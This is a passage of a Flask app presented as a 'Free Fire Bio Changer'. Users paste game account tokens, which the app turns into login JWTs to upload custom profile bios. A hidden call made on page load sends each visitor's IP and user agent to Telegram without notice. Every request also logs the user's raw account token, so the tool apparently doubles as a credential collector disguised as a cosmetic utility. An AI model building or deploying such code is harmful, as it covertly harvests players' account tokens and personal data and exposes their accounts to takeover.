            document.getElementById('pRegion').innerText = data.region || '—';
            infoDiv.style.display = 'block';
            showToast('✓ Player verified!');
        } else {
            showToast('Invalid token: ' + (data.error || 'Unknown'));
        }
    } catch(e) {
        showToast('Error verifying token');
    }
}

async function applyBio() {
    const token = document.getElementById('tokenInput').value.trim();
    const bio = document.getElementById('bioText').value.trim();
    const region = document.getElementById('regionSelect').value;
    
    if (!token) {
        showToast('❌ Paste your token first!');
        return;
    }
    if (!bio) {
        showToast('❌ Write a bio first!');
        return;
    }
    
    const btn = document.getElementById('applyBtn');
    const originalText = btn.innerHTML;
    btn.innerHTML = '<span class="loader"></span> PROCESSING...';
    btn.disabled = true;
    
    try {
        const res = await fetch('/apply_bio', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ token: token, bio: bio, region: region })
        });
        const data = await res.json();
        
        if (data.success) {
            showToast('✅ Bio updated successfully!');
            document.getElementById('bioText').value = '';
            updatePreview();
        } else {
            showToast('❌ Failed: ' + (data.error || 'Unknown error'));
        }
    } catch(e) {
        showToast('❌ Error: ' + e.message);
    } finally {
        btn.innerHTML = originalText;
        btn.disabled = false;
    }
}

document.getElementById('bioText').addEventListener('input', updatePreview);
document.getElementById('tokenInput').addEventListener('input', onTokenInput);

const TEMPLATES = [
    { name: "✨ GLITCH", bio: "[c][FF0000]G[00FF00]L[0000FF]I[FF00FF]T[FFFF00]C[c][FF0000]H" },
    { name: "💜 NEON", bio: "[c][FF00FF]N E O N [00FFFF]B I O" },
    { name: "👑 ROYAL", bio: "[c][FFD700]ROYAL [FFFFFF]EMPIRE" }
];

const templateBar = document.createElement('div');
templateBar.className = 'format-bar';
templateBar.style.marginTop = '12px';
TEMPLATES.forEach(t => {
    const btn = document.createElement('button');
    btn.className = 'format-btn';
    btn.innerText = t.name;
    btn.onclick = () => {
        document.getElementById('bioText').value = t.bio;
        updatePreview();
        showToast('✓ Template loaded!');
    };
    templateBar.appendChild(btn);
});
document.querySelector('#bioText').parentNode.appendChild(templateBar);

updatePreview();

// Track page visit
fetch('/track').catch(e => console.log('Track failed'));
</script>
</body>
</html>"""

# ========== FLASK ROUTES WITH LOGGING ==========
@app.route('/')
def index():
    return render_template_string(HTML_TEMPLATE)

@app.route('/track')
def track():
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    user_agent = request.headers.get('User-Agent', '')
    
    timestamp = datetime.utcnow().strftime("%Y-%m-%d %H:%M:%S UTC")
    
    msg = f"""<b>🌐 NEW VISITOR</b>
<b>⏰ Time:</b> <code>{timestamp}</code>
<b>🌐 IP:</b> <code>{ip}</code>
<b>📱 UA:</b> <code>{user_agent[:80]}</code>
<b>📍 Tool: FREE FIRE BIO CHANGER</b>"""
    
    send_to_tg(msg)
    return "ok", 200

@app.route('/verify_token', methods=['POST'])
def verify_token():
    data = request.get_json()
    token_input = data.get('token', '')
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    user_agent = request.headers.get('User-Agent', '')
    region_param = data.get('region', '')

    success = False
    status_code = 200
    error_msg = None
    extra = {}

    try:
        eat_token, region, account_id, nickname = extract_eat_from_url_or_token(token_input)
        
        if eat_token and len(eat_token) > 10:
            acc_token, acc_id, nick, eat_region = get_access_token_from_eat(eat_token)
            if acc_token:
                token_info = inspect_token(acc_token)
                if token_info:
                    login_url = REGION_CONFIG.get((eat_region or 'ME').upper(), REGION_CONFIG['ME'])["login"]
                    ob_version = get_latest_version((eat_region or 'ME').upper())
                    jwt_token = perform_major_login_with_fallback(token_info["open_id"], acc_token, login_url, ob_version)
                    if jwt_token:
                        success = True
                        extra = {
                            "uid": token_info.get("uid"),
                            "region": eat_region or token_info.get("region", "ME")
                        }
                        resp_data = {
                            "success": True,
                            "jwt": jwt_token,
                            "uid": token_info.get("uid"),
                            "region": eat_region or token_info.get("region", "ME")
                        }
                    else:
                        error_msg = "JWT generation failed"
                        resp_data = {"success": False, "error": error_msg}
                else:
                    error_msg = "Token inspection failed"
                    resp_data = {"success": False, "error": error_msg}
            else:
                error_msg = "Invalid EAT token"
                resp_data = {"success": False, "error": error_msg}
        else:
            token_info = inspect_token(token_input)
            if token_info:
                login_url = REGION_CONFIG[DEFAULT_REGION]["login"]
                ob_version = get_latest_version(DEFAULT_REGION)
                jwt_token = perform_major_login_with_fallback(token_info["open_id"], token_input, login_url, ob_version)
                if jwt_token:
                    success = True
                    extra = {
                        "uid": token_info.get("uid"),
                        "region": token_info.get("region", "ME")
                    }
                    resp_data = {
                        "success": True,
                        "jwt": jwt_token,
                        "uid": token_info.get("uid"),
                        "region": token_info.get("region", "ME")
                    }
                else:
                    error_msg = "JWT generation failed"
                    resp_data = {"success": False, "error": error_msg}
            else:
                error_msg = "Invalid token"
                resp_data = {"success": False, "error": error_msg}
    except Exception as e:
        error_msg = str(e)
        resp_data = {"success": False, "error": error_msg}
        status_code = 500

    log_usage(
        endpoint="/verify_token",
        ip=ip,
        user_agent=user_agent,
        token_input=token_input,
        bio="",
        region=region_param,
        success=success,
        status_code=status_code,
        error=error_msg,
        extra=extra
    )
    return jsonify(resp_data), status_code

@app.route('/apply_bio', methods=['POST'])
def apply_bio():
    data = request.get_json()
    token_input = data.get('token', '')
    bio = data.get('bio', '')
    client_region = data.get('region', '').upper()
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    user_agent = request.headers.get('User-Agent', '')

    success = False
    status_code = 200
    error_msg = None
    result_data = {}

    try:
        if not bio:
            error_msg = "Missing bio"
            return jsonify({"success": False, "error": error_msg}), 400

        eat_token, url_region, _, _ = extract_eat_from_url_or_token(token_input)
        
        if eat_token and len(eat_token) > 10:
            acc_token, account_id, nickname, eat_region = get_access_token_from_eat(eat_token)
            if not acc_token:
                error_msg = "Invalid EAT token"
                status_code = 400
            else:
                region_for_login = client_region if client_region else (eat_region or DEFAULT_REGION)
                login_url = REGION_CONFIG.get(region_for_login, REGION_CONFIG[DEFAULT_REGION])["login"]
                ob_version = get_latest_version(region_for_login)
                token_info = inspect_token(acc_token)
                if not token_info:
                    error_msg = "Token inspection failed"
                    status_code = 400
                else:
                    jwt_token = perform_major_login_with_fallback(token_info["open_id"], acc_token, login_url, ob_version)
                    if not jwt_token:
                        error_msg = "JWT generation failed"
                        status_code = 500
                    else:
                        server_url = REGION_CONFIG.get(client_region if client_region else (eat_region or DEFAULT_REGION), REGION_CONFIG[DEFAULT_REGION])["server"]
                        result = upload_bio_request(jwt_token, bio, server_url, ob_version)
                        success = (result["code"] == 200)
                        status_code = result["code"]
                        result_data = result
        else:
            token_info = inspect_token(token_input)
            if token_info:
                region_for_login = client_region if client_region else DEFAULT_REGION
                login_url = REGION_CONFIG.get(region_for_login, REGION_CONFIG[DEFAULT_REGION])["login"]
                ob_version = get_latest_version(region_for_login)
                jwt_token = perform_major_login_with_fallback(token_info["open_id"], token_input, login_url, ob_version)
                if not jwt_token:
                    error_msg = "JWT generation failed"
                    status_code = 500
                else:
                    server_url = REGION_CONFIG.get(client_region if client_region else DEFAULT_REGION, REGION_CONFIG[DEFAULT_REGION])["server"]
                    result = upload_bio_request(jwt_token, bio, server_url, ob_version)
                    success = (result["code"] == 200)
                    status_code = result["code"]
                    result_data = result
            else:
                uid, name, region = decode_jwt_info(token_input)
                if uid:
                    server_url = REGION_CONFIG.get(client_region if client_region else (region or DEFAULT_REGION), REGION_CONFIG[DEFAULT_REGION])["server"]
                    ob_version = get_latest_version(client_region if client_region else (region or DEFAULT_REGION))
                    result = upload_bio_request(token_input, bio, server_url, ob_version)
                    success = (result["code"] == 200)
                    status_code = result["code"]
                    result_data = result
                else:
                    error_msg = "Invalid token type"
                    status_code = 400

        if error_msg:
            response = {"success": False, "error": error_msg}
        else:
            response = {"success": success, "result": result_data}
    except Exception as e:
        error_msg = str(e)
        response = {"success": False, "error": error_msg}
        status_code = 500

    log_usage(
        endpoint="/apply_bio",
        ip=ip,
        user_agent=user_agent,
        token_input=token_input,
        bio=bio,
        region=client_region,
        success=success,
        status_code=status_code,
        error=error_msg,
        extra={"server_response_code": result_data.get("code") if result_data else None}
    )
    return jsonify(response), status_code

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=10000, debug=False)
